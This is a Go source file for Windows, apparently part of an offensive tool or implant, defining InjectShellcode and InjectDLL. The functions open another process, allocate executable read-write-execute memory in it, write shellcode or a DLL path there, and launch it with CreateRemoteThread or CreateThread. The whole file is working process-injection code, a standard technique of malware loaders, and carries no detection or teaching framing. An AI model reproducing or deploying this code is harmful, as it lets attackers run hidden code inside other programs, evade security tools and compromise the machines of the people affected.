//go:build windows

package win

import (
	"errors"
	"fmt"
	"os"
	"runtime"
	"unicode/utf16"
	"unsafe"

	"golang.org/x/sys/windows"
)

var (
	procVirtualAlloc       = modKernel32.NewProc("VirtualAlloc")
	procVirtualAllocEx     = modKernel32.NewProc("VirtualAllocEx")
	procCreateRemoteThread = modKernel32.NewProc("CreateRemoteThread")
	procCreateThread       = modKernel32.NewProc("CreateThread")
)

const (
	processAccess = 0x0002 | 0x0008 | 0x0010 | 0x0020 | 0x0400
	memCommit     = 0x1000
	memReserve    = 0x2000
	memPageRWX    = 0x40
)

// InjectShellcode runs position-independent code in the current process
// (pid 0 or own pid) or in a remote process.
func InjectShellcode(pid int, data []byte) error {
	if len(data) == 0 {
		return errors.New("shellcode is empty")
	}
	if pid == 0 || pid == os.Getpid() {
		return runLocalShellcode(data)
	}
	proc, err := windows.OpenProcess(processAccess, false, uint32(pid))
	if err != nil {
		return err
	}
	defer windows.CloseHandle(proc)

	addr, _, err := procVirtualAllocEx.Call(uintptr(proc), 0, uintptr(len(data)), memCommit|memReserve, memPageRWX)
	if addr == 0 {
		return errString("VirtualAllocEx", err)
	}
	var written uintptr
	if err := windows.WriteProcessMemory(proc, addr, &data[0], uintptr(len(data)), &written); err != nil {
		return err
	}
	runtime.KeepAlive(data)
	if int(written) != len(data) {
		return errors.New("short write into remote process")
	}
	thread, _, err := procCreateRemoteThread.Call(uintptr(proc), 0, 0, addr, 0, 0, 0)
	if thread == 0 {
		return errString("CreateRemoteThread", err)
	}
	_ = windows.CloseHandle(windows.Handle(thread))
	return nil
}

func runLocalShellcode(data []byte) error {
	addr, _, err := procVirtualAlloc.Call(0, uintptr(len(data)), memCommit|memReserve, memPageRWX)
	if addr == 0 {
		return errString("VirtualAlloc", err)
	}
	copy(unsafe.Slice((*byte)(unsafe.Pointer(addr)), len(data)), data)
	runtime.KeepAlive(data)
	thread, _, err := procCreateThread.Call(0, 0, addr, 0, 0, 0)
	if thread == 0 {
		return errString("CreateThread", err)
	}
	_ = windows.CloseHandle(windows.Handle(thread))
	return nil
}

// InjectDLL loads a DLL into a remote process with CreateRemoteThread +
// LoadLibraryW.
func InjectDLL(pid int, dllPath string) error {
	if dllPath == "" {
		return errors.New("dll path is required")
	}
	if pid <= 0 || pid == os.Getpid() {
		return errors.New("a remote pid is required")
	}
	proc, err := windows.OpenProcess(processAccess, false, uint32(pid))
	if err != nil {
		return err
	}
	defer windows.CloseHandle(proc)

	units := utf16.Encode([]rune(dllPath))
	units = append(units, 0)
	size := uintptr(len(units) * 2)
	addr, _, err := procVirtualAllocEx.Call(uintptr(proc), 0, size, memCommit|memReserve, memPageRWX)
	if addr == 0 {
		return errString("VirtualAllocEx", err)
	}
	var written uintptr
	if err := windows.WriteProcessMemory(proc, addr, (*byte)(unsafe.Pointer(&units[0])), size, &written); err != nil {
		return err
	}
	if written != size {
		return fmt.Errorf("WriteProcessMemory wrote %d of %d bytes", written, size)
	}
	runtime.KeepAlive(units)
	loadLibrary := modKernel32.NewProc("LoadLibraryW")
	thread, _, err := procCreateRemoteThread.Call(uintptr(proc), 0, 0, loadLibrary.Addr(), addr, 0, 0)
	if thread == 0 {
		return errString("CreateRemoteThread", err)
	}
	_ = windows.CloseHandle(windows.Handle(thread))
	return nil
}
